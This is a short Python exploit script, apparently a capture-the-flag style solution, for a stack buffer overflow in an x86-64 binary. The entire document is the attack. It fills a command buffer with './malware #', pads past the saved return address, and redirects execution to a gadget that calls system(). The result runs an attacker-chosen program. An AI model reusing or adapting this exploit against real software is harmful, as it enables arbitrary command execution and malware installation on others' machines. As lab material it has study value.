import struct
import sys

MOV_EDI_CALL_SYSTEM = 0x401A6B   # mov edi,0x6030d0; call system@plt

payload = b"./malware #"                 # -> command_buf
payload += b"A" * (24 - len(payload))    # 填到 saved rip 之前
payload += struct.pack("<Q", MOV_EDI_CALL_SYSTEM)
payload += b"\n"

sys.stdout.buffer.write(payload)